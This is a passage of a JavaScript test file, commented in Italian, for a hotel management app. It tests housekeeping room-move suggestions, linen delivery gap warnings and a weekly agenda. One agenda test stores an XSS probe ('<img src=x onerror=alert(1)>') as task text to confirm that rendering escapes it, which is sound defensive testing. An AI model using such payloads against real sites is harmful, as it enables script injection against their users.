  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [],
                tipi: { 'Art 12': 'AS DLX DP', 'Art 14': 'AS DLX DP', 'Art 16': 'AS SUP' } };
  ok('lo scambio in blocco c\'e\' sulla settimana', hkSuggestMoves(30, null).mosse.some(function (m) { return m.tipo === 'scambio-blocco'; }), true);
  var fuori = 0, giorniSenzaBlocco = 0;
  for (var i = 0; i < 7; i++) {
    var s = hkSuggestMoves(30, i);
    (s.mosse || []).forEach(function (m) { var f = m.giorni[i]; if (!f || f.sn >= f.so - 0.01) fuori++; });
    var sett = hkSuggestMoves(30, null).mosse.filter(function (m) { return m.tipo === 'scambio-blocco'; });
    if (sett.length && !(s.mosse || []).some(function (m) { return m.tipo === 'scambio-blocco'; })) giorniSenzaBlocco++;
  }
  ok('nessuna mossa che non migliora il giorno scelto', fuori, 0);
  ok('e lo scambio in blocco non compare dove non serve', giorniSenzaBlocco > 0, true);
  ok('la nota non parla piu\' di mosse che non toccano il giorno', /non tocca/.test(renderHkSuggestions(1)), false);

  // 2) Oggi e' G2; domani (G3) partono Art 5 e Art 6, arrivati ieri: 2-0, niente da fare.
  var base = new Date(); base.setHours(12, 0, 0, 0); base.setDate(base.getDate() - 2);
  G = giorni(base);
  riempi(G, { 'Art 5':  ['.', 'A', 'F', 'P', '.', '.', '.'],
              'Art 6':  ['.', 'A', 'F', 'P', '.', '.', '.'],
              'Art 14': ['.', '.', '.', '.', '.', '.', '.'] });
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [],
                tipi: { 'Art 5': 'AS DLX DP', 'Art 6': 'AS DLX DP', 'Art 14': 'AS DLX DP' } };
  pianoNavIdx = 3;
  var d = hkSuggestMoves(30, 3);
  ok('domani e\' 2-0',                      d.giorni[3].pM + '-' + d.giorni[3].pA, '2-0');
  ok('nessuna mossa per domani',            d.totMosse || 0, 0);
  ok('ogni camera e\' un ospite gia\' in casa', d.ostacoli.length === 2 && d.ostacoli.every(function (o) { return /^ospite già in casa/.test(o.perche); }), true);
  var txt = renderHkSuggestions(3).replace(/<[^>]*>/g, '');
  ok('il pannello lo dice in una frase',    /sono tutte di ospiti già in casa \(Art 5, Art 6\)/.test(txt), true);
  ok('senza il consiglio sulle tipologie',  /tipologie diverse/.test(txt), false);

  pianoData = _piano; pianoNavIdx = _nav;
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Bilanciamento: niente giri a vuoto fra camere');
// 28/10/2026. "Mi fai spostare da 15 a 5 una prenotazione identica per lunghezza a quella
// che mi fai spostare da 5 a 17": Art 5 resta com'era, 15 e 17 stanno dallo stesso lato,
// tempo perso. Nessuna mossa fa uscire da una camera un soggiorno con le stesse date di uno
// appena entrato (con "Fatto nel PMS" o in un passo precedente), ne' il contrario.
(function () {
  var _piano = pianoData;
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(2027, 8, 3 + i, 12);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/2027',
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  var CHIAVE = { F: 'fermate', P: 'partenze', C: 'cambi', A: 'arrivi' };
  var CELLE = { 'Art 5':  ['.', '.', '.', '.', '.', '.', '.'],
                'Art 6':  ['.', 'A', 'F', 'F', 'F', 'P', '.'],
                'Art 15': ['.', '.', '.', 'A', 'F', 'P', '.'],
                'Art 17': ['.', '.', '.', '.', '.', '.', '.'] };
  Object.keys(CELLE).forEach(function (r) {
    CELLE[r].forEach(function (c, i) { if (CHIAVE[c]) G[i].soulart[CHIAVE[c]].push(r); });
  });
  var base = { stampato: G[0].data, giorni: G, incArr: [], incPar: [],
               tipi: { 'Art 5': 'AS DLX DP', 'Art 6': 'AS DLX DP', 'Art 15': 'AS DLX DP', 'Art 17': 'AS DLX DP' } };
  // Fatto nel PMS: la prenotazione G3 → G5 passa da Art 15 ad Art 5.
  var fatte = [{ id: 'x1', righe: [{ da: 'Art 15', a: 'Art 5', s: G[3].data, e: G[5].data }] }];
  var eff = _hkPianoEffettivo(base, fatte);
  pianoData = eff.piano;
  ok('lo spostamento fatto e\' applicato',  eff.esiti.x1, 'attesa');
  function daCinque(mosse) {
    return mosse.filter(function (m) {
      return (_hkRigheDaMossa(m, pianoData) || []).some(function (r) { return r.da === 'Art 5' && r.s === G[3].data; });
    });
  }
  var s = hkSuggestMoves(30, null);
  ok('G5 e\' sbilanciato (2 a 0)',          s.giorni[5].pM + '-' + s.giorni[5].pA, '2-0');
  ok('nessuna mossa rimanda fuori da Art 5 la stessa prenotazione', daCinque(s.mosse).length, 0);
  ok('ma una mossa per pareggiare c\'e\' (Art 6)', s.mosse.some(function (m) { return m.from === 'Art 6'; }), true);
  // Prova che il controllo sopra puo' fallire: senza la memoria degli spostamenti fatti
  // il motore la proporrebbe.
  delete pianoData._hkMossi;
  ok('senza memoria la proporrebbe',        daCinque(hkSuggestMoves(30, null).mosse).length > 0, true);
  pianoData = _piano;
})();

sez('Consumo Biancheria: l\'avviso dei dati mancanti (07/11/2026)');
(function(){
  // Caso reale: la consegna di giovedi' 05/11 non registrata, e il sabato confrontava col
  // sacco del martedi'. 2026-11-07 e' un sabato.
  var prima=_bia,ph=_biaHotel;
  var Q=function(n){var q=_biaVuote();q.Federa=n;return q;};
  var oggi=new Date(2026,10,7);
  var cons=function(h,dd){return dd.map(function(d,i){return{id:h+'c'+i,hotel:h,data:d,q:Q(5)};});};
  var tutti=['31/10/2026','01/11/2026','02/11/2026','03/11/2026','04/11/2026','05/11/2026','06/11/2026'];
  _bia={consumi:cons('sa',tutti).concat(cons('bh',tutti)),giri:[
    {id:'s1',hotel:'sa',data:'31/10/2026',consegnato:Q(9),ricevuto:Q(9)},
    {id:'s2',hotel:'sa',data:'03/11/2026',consegnato:Q(9),ricevuto:Q(9)},
    {id:'b1',hotel:'bh',data:'31/10/2026',consegnato:Q(9),ricevuto:Q(9)},
    {id:'b2',hotel:'bh',data:'03/11/2026',consegnato:Q(9),ricevuto:Q(9)},
    {id:'b3',hotel:'bh',data:'05/11/2026',consegnato:Q(9),ricevuto:Q(9)}]};
  var b=_biaBuchi('sa',oggi);
  ok('la consegna di giovedi\' mancante si vede',   b.consegne.join(','), '05/11/2026');
  ok('oggi non conta (e\' in "Cosa fare oggi")',     b.consegne.indexOf('07/11/2026'), -1);
  ok('consumi completi: niente da dire',            b.consumi.length, 0);
  ok('l\'altra struttura e\' a posto',              _biaNBuchi(_biaBuchi('bh',oggi)), 0);
  // Un giorno di consumi che manca, e una consegna con "Ha portato" mai scritto.
  _bia.consumi=_bia.consumi.filter(function(c){return !(c.hotel==='bh'&&c.data==='02/11/2026');});
  _bia.giri[4].ricevuto=_biaVuote();
  var bb=_biaBuchi('bh',oggi);
  ok('il giorno senza consumi si vede',             bb.consumi.join(','), '02/11/2026');
  ok('la consegna senza "Ha portato" si vede',      bb.senzaPortato.join(','), '05/11/2026');
  ok('ma non e\' contata come non registrata',      bb.consegne.length, 0);
  // Una consegna segnata il giorno prima del calendario copre quel giorno.
  _bia.giri.push({id:'s3',hotel:'sa',data:'04/11/2026',consegnato:Q(9),ricevuto:Q(9)});
  ok('consegna di mercoledi\' copre il giovedi\'',  _biaBuchi('sa',oggi).consegne.length, 0);
  // Prima della prima consegna e dell'inizio del conteggio non si segnala nulla.
  ok('prima della prima consegna: niente',          _biaBuchi('sa',oggi).consegne.indexOf('31/10/2026'), -1);
  // L'avviso sta in cima alla pagina, per tutte e due le strutture, anche guardandone una.
  _bia.giri.pop();
  var box={innerHTML:''},vero=document.getElementById;
  document.getElementById=function(id){return id==='bia-content'?box:null;};
  // Il disegno della pagina prende «oggi» da _biaOggi(): va fermato al 07/11 come il resto del
  // caso, altrimenti col passare dei giorni le consegne mancanti superano le 8 in vista e il
  // 05/11 finisce fra «i più vecchi» (falliva dal 25/11/2026 senza nessun difetto nel codice).
  var oggiVero=_biaOggi;_biaOggi=function(){return new Date(oggi.getTime());};
  try{_biaHotel='bh';biaRender();}finally{document.getElementById=vero;_biaOggi=oggiVero;}
  var hh=box.innerHTML,i=hh.indexOf('id="bia-buchi"');
  ok('l\'avviso c\'e\'',                            i>=0, true);
  ok('ed e\' prima di "Cosa fare oggi"',            i>=0&&i<hh.indexOf('Cosa fare oggi'), true);
  ok('nomina la consegna SoulArt anche dal Boutique',/biaVaiA\('sa','consegna','05\/11\/2026'\)/.test(hh), true);
  _bia={consumi:[],giri:[]};
  ok('archivio vuoto: avviso verde',                /Archivio completo/.test(_biaBoxBuchi(oggi)), true);
  _bia=prima;_biaHotel=ph;
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Agenda della settimana');
(function(){
  // La settimana parte di lunedi' anche quando oggi e' domenica, e non salta col cambio d'ora.
  ok('domenica 08/11: lunedi\' e\' il 02/11',      _agLunediDi('2026-11-08'), '2026-11-02');
  ok('lunedi\' resta se stesso',                   _agLunediDi('2026-11-02'), '2026-11-02');
  ok('7 giorni, da lunedi\' a domenica',           _agSettimana('2026-10-19').join(','), '2026-10-19,2026-10-20,2026-10-21,2026-10-22,2026-10-23,2026-10-24,2026-10-25');
  ok('dopo il cambio d\'ora del 25/10 si va avanti',_agPiuGiorni('2026-10-25',1), '2026-10-26');
  ok('fine mese',                                  _agPiuGiorni('2026-11-30',1), '2026-12-01');
  var L=[
    {id:'a',giorno:'2026-11-03',testo:'Chiamare il fornitore',fatto:false,ts:1},
    {id:'b',giorno:'2026-11-03',testo:'Gia\' fatto',fatto:true,ts:2},
    {id:'c',giorno:'2026-11-08',testo:'Oggi',fatto:false,ts:3},
    {id:'d',giorno:'2026-10-30',testo:'Vecchio',fatto:false,ts:4}
  ];
  // Rimasti indietro: solo i non fatti di prima di oggi, dal piu' vecchio.
  ok('rimasti indietro: non fatti e passati',      _agArretrati(L,'2026-11-08').map(function(t){return t.id;}).join(','), 'd,a');
  var G=[{id:'x',giorno:'g',testo:'tardi',ora:'18:00',fatto:false,ts:1},{id:'y',giorno:'g',testo:'fatto',ora:'08:00',fatto:true,ts:2},
         {id:'z',giorno:'g',testo:'senza ora',ora:'',fatto:false,ts:3},{id:'w',giorno:'g',testo:'presto',ora:'09:00',fatto:false,ts:4}];
  ok('nel giorno: prima con l\'ora, poi senza, i fatti in fondo', _agDelGiorno(G,'g').map(function(t){return t.id;}).join(','), 'w,x,z,y');
  // L'elenco si scrive da piu' postazioni: deve passare dalla fusione a tre, mai da kvSet.
  ok('si salva con la fusione a tre',              /_qmElencoSalva\(\s*AG_KEY/.test(String(_agScrivi)), true);
  ok('nessun kvSet diretto sull\'agenda',          /kvSet\(/.test(String(_agScrivi)+String(agLoad)), false);
  ok('e\' fra gli elenchi condivisi',              QM_ELENCHI_CONDIVISI.hasOwnProperty('qm_agenda'), true);
  ok('entra nel backup',                           qmBackupChiavi(1).indexOf('qm_agenda')>=0, true);
  ok('aprendo la vista si rilegge il cloud',       /_qmElencoAggiorna\(\s*AG_KEY/.test(String(agLoad)), true);
  // Un aggiornamento arrivato da un'altra postazione non ridisegna mentre si scrive.
  ok('niente ridisegno sotto le dita',             /_qmOccupato\(\)/.test(String(_agDopoFusione)), true);
  // Il testo e' scritto da noi, ma passa comunque da _esc: si incolla di tutto.
  var vero=localStorage.getItem('qm_agenda');
  localStorage.setItem('qm_agenda',JSON.stringify([{id:'q',giorno:_agOggi(),testo:'<img src=x onerror=alert(1)>',fatto:false,ts:1}]));
  var box={innerHTML:''},ge=document.getElementById;
  document.getElementById=function(id){return id==='agenda-content'?box:null;};
  try{_agLunedi=null;agRender();}finally{document.getElementById=ge;}
  ok('il testo dell\'impegno e\' protetto',         box.innerHTML.indexOf('<img src=x')<0 && box.innerHTML.indexOf('&lt;img src=x')>=0, true);
  ok('l\'impegno di oggi compare nella settimana',  /ag-oggi/.test(box.innerHTML), true);
  if(vero==null)localStorage.removeItem('qm_agenda');else localStorage.setItem('qm_agenda',vero);
})();

// Rimasti indietro e portati avanti: il giorno in cui erano previsti non si perde (14/11/2026).
sez('Agenda: chi resta indietro lascia la traccia nel suo giorno');
(function(){
  var oggi=_agOggi(),ieri=_agPiuGiorni(oggi,-1),avant=_agPiuGiorni(oggi,-2),dom=_agPiuGiorni(oggi,1);
  var t={id:'r',giorno:avant,testo:'Ordine detersivi',fatto:false};
  _agSposta(t,oggi,oggi);
  ok('portato a oggi: ricorda il giorno previsto',  t.previsto, avant);
  _agSposta(t,dom,oggi);
  ok('spostato ancora: resta il primo giorno',      t.previsto, avant);
  var u={id:'u',giorno:avant,testo:'x',fatto:false};_agSposta(u,ieri,oggi);_agSposta(u,avant,oggi);
  ok('riportato al suo giorno: niente traccia',     'previsto' in u, false);
  var f={id:'f',giorno:dom,testo:'futuro',fatto:false};_agSposta(f,_agPiuGiorni(dom,1),oggi);
  ok('un impegno futuro spostato: nessuna traccia', 'previsto' in f, false);
  var vero=localStorage.getItem('qm_agenda');
  localStorage.setItem('qm_agenda',JSON.stringify([
    {id:'p',giorno:'2026-11-05',previsto:'2026-11-03',testo:'Chiamare Raimondo',fatto:false,ts:1},
    {id:'q',giorno:'2026-11-04',testo:'Firmare DDT',fatto:false,ts:2}]));
  var box={innerHTML:''},ge=document.getElementById,lu=_agLunedi;
  document.getElementById=function(id){return id==='agenda-content'?box:null;};
  try{_agLunedi='2026-11-02';agRender();}finally{document.getElementById=ge;_agLunedi=lu;}
  var h=box.innerHTML,i=h.indexOf('class="ag-week"'),sett=h.slice(i);
  ok('il giorno previsto mostra dove e\' andato',   /ag-spostato[\s\S]*spostato al gio 5 nov[\s\S]*Chiamare Raimondo/.test(sett), true);
  ok('oggi dice da quando era previsto',            /ag-da">previsto mar 3 nov/.test(sett), true);
  ok('il rimasto indietro resta nel suo giorno',    /ag-ritardo[\s\S]*Firmare DDT<\/span><span class="ag-sotto"><span class="ag-quando">in ritardo/.test(sett), true);
  ok('niente piu\' riquadro "Rimasti indietro"',  /Rimasti indietro|agTuttiAOggi/.test(h), false);
  // La freccia chiede il giorno: 14 giorni (questa settimana e la prossima), e il ritorno al previsto.
  var sc=_agScelta({id:'p',giorno:oggi,previsto:'2026-11-03',fatto:false},oggi);
  ok('la freccia offre 14 giorni',                  (sc.match(/agSpostaA\('p','\d{4}-\d\d-\d\d'\)/g)||[]).length, 15);
  ok('fino alla domenica della settimana prossima', sc.indexOf("'"+_agPiuGiorni(_agLunediDi(oggi),13)+"'")>=0, true);
  ok('e il ritorno al giorno previsto',             /Riporta al giorno previsto/.test(sc), true);
  ok('il giorno dov\'e\' adesso non si sceglie',   /disabled onclick="agSpostaA\('p','/.test(sc.replace(/\s+/g,' ').replace(/" disabled/g,'" disabled')), true);
  ok('la freccia non sposta piu\' da sola',         /agScegliGiorno\(/.test(String(agMenuVoce))&&!/agDomani/.test(String(_agRiga)+String(agMenuVoce)), true);
  // Riportato al suo giorno torna in ritardo, non evaso.
  localStorage.setItem('qm_agenda',JSON.stringify([{id:'v',giorno:oggi,previsto:'2026-11-03',testo:'Torna indietro',fatto:false,ts:1}]));
  var ar=agRender;agRender=function(){};
  try{agSpostaA('v','2026-11-03');}finally{agRender=ar;}
  var v=_agLeggi()[0];
  ok('riportato: di nuovo nel giorno previsto',     v.giorno, '2026-11-03');
  ok('e di nuovo non evaso',                        !v.fatto&&!('previsto' in v)&&v.giorno<_agOggi(), true);
  document.getElementById=function(id){return id==='agenda-content'?box:null;};
  try{_agLunedi='2026-11-02';agRender();}finally{document.getElementById=ge;_agLunedi=lu;}
  ok('e torna rosso, in ritardo',                   /ag-ritardo[\s\S]*Torna indietro<\/span><span class="ag-sotto"><span class="ag-quando">in ritardo/.test(box.innerHTML), true);
  if(vero==null)localStorage.removeItem('qm_agenda');else localStorage.setItem('qm_agenda',vero);
})();

// L'ordine degli impegni si sceglie a mano (17/11/2026).
sez('Agenda: ordine degli impegni a mano');
(function(){
  var g='2026-11-20';
  var mk=function(){return [
    {id:'a',giorno:g,testo:'A',ora:'09:00',fatto:false,ts:1},
    {id:'b',giorno:g,testo:'B',ora:'',fatto:false,ts:2},
    {id:'c',giorno:g,testo:'C',ora:'',fatto:false,ts:3},
    {id:'f',giorno:g,testo:'fatto',ora:'08:00',fatto:true,ts:4},
    {id:'x',giorno:'2026-11-21',testo:'X',ora:'',fatto:false,ts:5}];};
  var ordine=function(l){return _agDelGiorno(l,g).map(function(t){return t.id;}).join(',');};
  var L=mk();
  ok('senza spostamenti: l\'ordine di sempre',      ordine(L), 'a,b,c,f');
  // Maniglia (proposta C, 17/11/2026): dove cade l'impegno lasciato sopra un altro.
  ok('meta\' alta: prima di quello',                _agDoveCade(L,'c',g,'a',false), 'a');
  ok('meta\' bassa: prima del successivo',          _agDoveCade(L,'c',g,'a',true), 'b');
  ok('meta\' bassa dell\'ultimo: in fondo',         _agDoveCade(L,'a',g,'c',true), null);
  ok('sopra un fatto: in fondo',                    _agDoveCade(L,'a',g,'f',false), null);
  ok('lasciato: A dopo B',                          _agTrascinaFine(L,'a',g,'c','2026-11-17')&&ordine(L), 'b,a,c,f');
  ok('lasciato in cima',                            _agTrascinaFine(L,'c',g,'b','2026-11-17')&&ordine(L), 'c,b,a,f');
  ok('un fatto non si trascina',                    _agTrascinaFine(L,'f',g,'c','2026-11-17'), false);
  ok('senza giorno sotto il dito: niente',          _agTrascinaFine(L,'a',null,null,'2026-11-17'), false);
  L.push({id:'n',giorno:g,testo:'nuovo',ora:'07:00',fatto:false,ts:9});
  ok('un impegno nuovo va dopo quelli in fila',     ordine(L), 'c,b,a,n,f');
  _agMettiInFila(L,'n',g,'b');
  ok('messo prima di un altro',                     ordine(L), 'c,n,b,a,f');
  // Trascinato su un altro giorno: cambia giorno e si mette in fila li'.
  var x=L.filter(function(t){return t.id==='x';})[0];
  ok('da un altro giorno, prima di B',              _agTrascinaFine(L,'x',g,'b','2026-11-17')&&ordine(L), 'c,n,x,b,a,f');
  var y={id:'y',giorno:'2026-11-12',testo:'vecchio',fatto:false,ts:10};L.push(y);
  _agTrascinaFine(L,'y',g,null,'2026-11-17');
  ok('da un giorno passato: ricorda il previsto',   y.giorno+'|'+y.previsto, g+'|2026-11-12');
  var c=L.filter(function(t){return t.id==='c';})[0];
  _agSposta(c,'2026-11-22','2026-11-17');
  ok('spostato con la freccia perde il posto',      'pos' in c, false);
  // La riga: un solo ⋯ a destra, la maniglia a sinistra, le pillole sotto il testo.
  var r1=_agRiga({id:'q',giorno:'2026-11-10',previsto:'2026-11-03',testo:'INSERIMENTO C59',fatto:false},false);
  ok('a destra un solo pulsante (⋯)',               (r1.match(/class="ag-ico[ "]/g)||[]).length, 1);
  ok('niente piu\' frecce nella riga',              /agSuGiu|agScegliGiorno|agElimina/.test(r1), false);
  ok('la maniglia prende l\'impegno',               /ag-maniglia" onpointerdown="agPrendi\(event,'q'\)"/.test(r1), true);
  ok('le pillole vanno sotto il testo',             /INSERIMENTO C59<\/span><span class="ag-sotto"><span class="ag-quando">in ritardo<\/span><span class="ag-da">previsto/.test(r1), true);
  var r2=_agRiga({id:'q',giorno:g,testo:'fatto',fatto:true},false);
  ok('un fatto non ha la maniglia',                 /agPrendi/.test(r2), false);
  // Il menu ⋯: Sposta, Modifica, Elimina.
  var mv=_agMenuAperto;_agMenuAperto='q';
  var m1=_agRiga({id:'q',giorno:g,testo:'t',fatto:false},false),m2=_agRiga({id:'q',giorno:g,testo:'t',fatto:true},false);
  _agMenuAperto=mv;
  ok('il menu ha Sposta, Modifica, Elimina',        /agMenuVoce\('sposta','q'\)[\s\S]*agMenuVoce\('modifica','q'\)[\s\S]*agMenuVoce\('elimina','q'\)/.test(m1), true);
  ok('un fatto non si sposta dal menu',             /agMenuVoce\('sposta'/.test(m2), false);
  ok('menu chiuso: niente menu',                    /ag-menu"/.test(r1), false);
  ok('la fila si salva con la fusione a tre',       /_agTrascinaFine\([\s\S]*_agScrivi\(/.test(String(_agFineTrascina))&&!/kvSet\(/.test(String(_agFineTrascina)), true);
  ok('niente ridisegno durante il trascinamento',   /!_agDrag/.test(String(_agDopoFusione)), true);
  // Disegnata: nell'ordine scelto, con i giorni che sanno chi sono (per il dito).
  var vero=localStorage.getItem('qm_agenda'),lu=_agLunedi;
  localStorage.setItem('qm_agenda',JSON.stringify(mk().map(function(t){if(t.id==='c')t.pos=0;if(t.id==='a')t.pos=1;if(t.id==='b')t.pos=2;return t;})));
  var box={innerHTML:''},ge=document.getElementById;
  document.getElementById=function(id){return id==='agenda-content'?box:null;};
  try{_agLunedi='2026-11-16';agRender();}finally{document.getElementById=ge;_agLunedi=lu;}
  var h=box.innerHTML;
  ok('disegnati nell\'ordine scelto',              /data-id="c"[\s\S]*data-id="a"[\s\S]*data-id="b"/.test(h), true);
  ok('ogni giorno porta la sua data',               /class="ag-day[^"]*" data-iso="2026-11-20"/.test(h), true);
  if(vero==null)localStorage.removeItem('qm_agenda');else localStorage.setItem('qm_agenda',vero);
})();

// Il turno del QM in ogni giorno dell'Agenda (17/11/2026). Nomi del planning come in DEPTS.
sez('Agenda: il mio turno in ogni giorno');
(function(){
  var WD={giorni:[
    {label:'Lun 16/11',date:'2026-11-16',shifts:{'Presta P.':'P','Maddaloni M.':'AC'}},
    {label:'Mar 17/11',date:'2026-11-17',shifts:{'Presta P.':'R','Maddaloni M.':'P'}},
    {label:'Mer 18/11',date:'2026-11-18',shifts:{'Presta P.':'-'}},
    {label:'Gio 19/11',date:'2026-11-19',shifts:{'Presta P.':'FERIE'}},
    {label:'Ven 20/11',date:'2026-11-20',shifts:{'Maddaloni M.':'P'}}]};
  var AR={'2026-11-09':{dal:'2026-11-09',al:'2026-11-15',giorni:[{data:'2026-11-10',shifts:{'Presta P.':'P 9-17'}}],ts:1}};
  var t=_agTurnoQM('2026-11-16',WD,AR);
  ok('il turno del giorno dal planning caricato',   t&&t.testo+'|'+t.riposo, 'P|false');
  t=_agTurnoQM('2026-11-17',WD,AR);
  ok('R e\' un riposo',                             t&&t.testo+'|'+t.riposo, 'Riposo|true');
  t=_agTurnoQM('2026-11-19',WD,AR);
  ok('le ferie si chiamano ferie',                  t&&t.testo, 'Ferie');
  ok('il trattino non mostra niente',               _agTurnoQM('2026-11-18',WD,AR), null);
  t=_agTurnoQM('2026-11-20',WD,AR);
  ok('nel planning ma senza il mio nome: riposo',   t&&t.riposo, true);
  t=_agTurnoQM('2026-11-10',WD,AR);
  ok('le settimane passate dall\'archivio',         t&&t.testo, 'P 9-17');
  // findWeekDayIndex ripiega sul giorno della settimana: qui non si deve.
  ok('lunedi\' di un\'altra settimana: niente',     _agTurnoQM('2026-11-23',WD,AR), null);
  ok('senza turno caricato non si inventa',         _agTurnoQM('2026-11-16',null,{}), null);
  ok('il riposo e\' rosso',                         /ag-turno-riposo/.test(_agTurnoPill({riposo:true,testo:'Riposo'})), true);
  ok('il codice del turno passa da _esc',           _agTurnoPill({riposo:false,testo:'<b>x'}).indexOf('<b>')<0, true);
  // Nella settimana disegnata: in testa al giorno giusto.
  var vero=localStorage.getItem('qm_agenda'),wd=weekData,lu=_agLunedi;
  localStorage.setItem('qm_agenda','[]');
  var box={innerHTML:''},ge=document.getElementById;
  document.getElementById=function(id){return id==='agenda-content'?box:null;};
  try{weekData=WD;_agLunedi='2026-11-16';agRender();}finally{document.getElementById=ge;weekData=wd;_agLunedi=lu;}
  var h=box.innerHTML.replace(/>\s+</g,'><');
  ok('lunedi\' 16 porta «Turno P» nella testa',     /Lunedì<\/span><span class="ag-day-data">16 nov<\/span>(<span class="ag-pill">oggi<\/span>)?<span class="ag-turno"[^>]*>Turno P<\/span>/.test(h), true);
  ok('martedi\' 17 porta «Riposo» in rosso',        /Martedì[\s\S]{0,200}?ag-turno ag-turno-riposo[^>]*>Riposo</.test(h), true);
  ok('mercoledi\' 18 (trattino) senza turno',       /Mercoledì<\/span><span class="ag-day-data">18 nov<\/span>(<span class="ag-pill">oggi<\/span>)?<\/div>/.test(h.replace(/\s+<\/div>/g,'</div>')), true);
  if(vero==null)localStorage.removeItem('qm_agenda');else localStorage.setItem('qm_agenda',vero);
  // Arrivato un turno nuovo l'Agenda si aggiorna, ma non sotto le dita.
  ok('un turno nuovo ridisegna l\'Agenda',          /agRender\(\)/.test(String(loadWeekData))&&/_qmOccupato\(\)[\s\S]{0,20}agRender/.test(String(loadWeekData)), true);
})();

// Impegni senza data (29/11/2026, QM: «segnare dei to do non ancora inseriti in un calendario»).
sez('Agenda: impegni da pianificare, senza data');
(function(){
  var oggi=_agOggi(),avant=_agPiuGiorni(oggi,-2),dom=_agPiuGiorni(oggi,1);
  ok('il segnaposto non e\' vuoto (le versioni vecchie lo scarterebbero)', !!AG_SENZA, true);
  ok('viene dopo ogni data: mai «in ritardo»',      AG_SENZA>'9999-12-31', true);
  var t={id:'s',giorno:avant,testo:'x',fatto:false,pos:2};
  _agSposta(t,AG_SENZA,oggi);
  ok('tolto dal calendario: senza data',           t.giorno, AG_SENZA);
  ok('e senza traccia del giorno lasciato',         'previsto' in t, false);
  ok('e senza posto in fila',                       'pos' in t, false);
  _agSposta(t,dom,oggi);
  ok('messo in un giorno: c\'e\' arrivato',         t.giorno+'|'+('previsto' in t), dom+'|false');
  var tp={id:'p',giorno:oggi,previsto:avant,testo:'y',fatto:false};_agSposta(tp,AG_SENZA,oggi);
  ok('anche con un previsto: la traccia si toglie', 'previsto' in tp, false);
  var L=[{id:'a',giorno:oggi,testo:'A',fatto:false,ts:1},{id:'b',giorno:AG_SENZA,testo:'B',fatto:false,ts:2}];
  ok('trascinato dentro «Da pianificare»',          _agTrascinaFine(L,'a',AG_SENZA,'b',oggi)&&_agDelGiorno(L,AG_SENZA).map(function(x){return x.id;}).join(','), 'a,b');
  ok('la riga senza data non e\' in ritardo',       /ag-ritardo|in ritardo/.test(_agRiga({id:'q',giorno:AG_SENZA,testo:'t',fatto:false},false)), false);
  var mv=_agMenuAperto;_agMenuAperto='q';
  var m=_agRiga({id:'q',giorno:AG_SENZA,testo:'t',fatto:false},false);_agMenuAperto=mv;
  ok('dal menu: «Metti in un giorno»',              /Metti in un giorno/.test(m), true);
  var sc=_agScelta({id:'q',giorno:oggi,fatto:false},oggi),sc2=_agScelta({id:'q',giorno:AG_SENZA,fatto:false},oggi);
  ok('la scelta del giorno offre «Da pianificare»', sc.indexOf("agSpostaA('q','"+AG_SENZA+"')")>=0, true);
  ok('ma non a chi e\' gia\' senza data',           sc2.indexOf("'"+AG_SENZA+"'")<0, true);
  var vero=localStorage.getItem('qm_agenda'),lu=_agLunedi;
  localStorage.setItem('qm_agenda',JSON.stringify([
    {id:'n1',giorno:AG_SENZA,testo:'<b>Preventivo tende',fatto:false,ts:1},
    {id:'n2',giorno:AG_SENZA,testo:'Fatto senza data',fatto:true,ts:2}]));
  ok('si legge (non viene scartato)',               _agLeggi().length, 2);
  var bv={textContent:'',style:{}},ge=document.getElementById,fx=AG_FISSI;
  document.getElementById=function(id){return id==='agendaBadge'?bv:null;};
  AG_FISSI=[];   // gli impegni fissi di oggi conterebbero: qui si guarda solo il senza data
  try{_agBadge();}finally{document.getElementById=ge;AG_FISSI=fx;}
  ok('nel badge non conta',                         bv.style.display, 'none');
  var box={innerHTML:''};
  document.getElementById=function(id){return id==='agenda-content'?box:null;};
  try{_agLunedi='2026-11-02';agRender();var h1=box.innerHTML;_agLunedi='2027-03-01';agRender();var h2=box.innerHTML;}
  finally{document.getElementById=ge;_agLunedi=lu;}
  var i=h1.indexOf('ag-senza'),w=h1.indexOf('class="ag-week"');
  ok('il riquadro c\'e\', sopra la settimana',      i>=0&&i<w, true);
  ok('e si puo\' trascinarci sopra',                h1.indexOf('class="ag-day ag-senza" data-iso="'+AG_SENZA+'"')>=0, true);
  ok('gli impegni senza data stanno nel riquadro',  /Preventivo tende/.test(h1.slice(i,w))&&!/Preventivo tende/.test(h1.slice(w)), true);
  ok('in ogni settimana',                           /Preventivo tende/.test(h2), true);
  ok('il testo passa da _esc',                      h1.indexOf('<b>Preventivo')<0, true);
  ok('si aggiunge senza data',                      h1.indexOf("agAggiungi('"+AG_SENZA+"')")>=0, true);
  ok('i fatti senza data si possono togliere',      /agTogliFatti/.test(h2), true);
  if(vero==null)localStorage.removeItem('qm_agenda');else localStorage.setItem('qm_agenda',vero);
})();

// Impegni fissi (02/12/2026, QM: «lunedi', mercoledi' e venerdi': distinte Raimondo; tutti i
// giorni consumi Raimondo; nei giorni in cui sono di riposo queste voci non metterle»).
sez('Agenda: impegni fissi (Distinte e Consumi Biancheria), non nei giorni di riposo');
(function(){
  var WD={giorni:[
    {label:'Lun 07/12',date:'2026-12-07',shifts:{'Presta P.':'P'}},
    {label:'Mar 08/12',date:'2026-12-08',shifts:{'Presta P.':'R'}},
    {label:'Mer 09/12',date:'2026-12-09',shifts:{'Presta P.':'FERIE'}},
    {label:'Ven 11/12',date:'2026-12-11',shifts:{'Maddaloni M.':'P'}}]};
  var nomi=function(a){return a.map(function(t){return t.testo;}).sort().join(',');};
  ok('lunedi\' con turno: distinte e consumi',       nomi(_agFissiDel('2026-12-07',new Set(),WD,{})), 'Consumi Biancheria,Distinte Raimondo');
  ok('martedi\' di riposo: niente',                  _agFissiDel('2026-12-08',new Set(),WD,{}).length, 0);
  ok('mercoledi\' di ferie: niente distinte ne\' consumi', _agFissiDel('2026-12-09',new Set(),WD,{}).filter(function(t){return t.fisso==='distinte'||t.fisso==='consumi';}).length, 0);
  ok('giovedi\' senza turno noto: solo i consumi',   nomi(_agFissiDel('2026-12-10',new Set(),WD,{})), 'Consumi Biancheria');
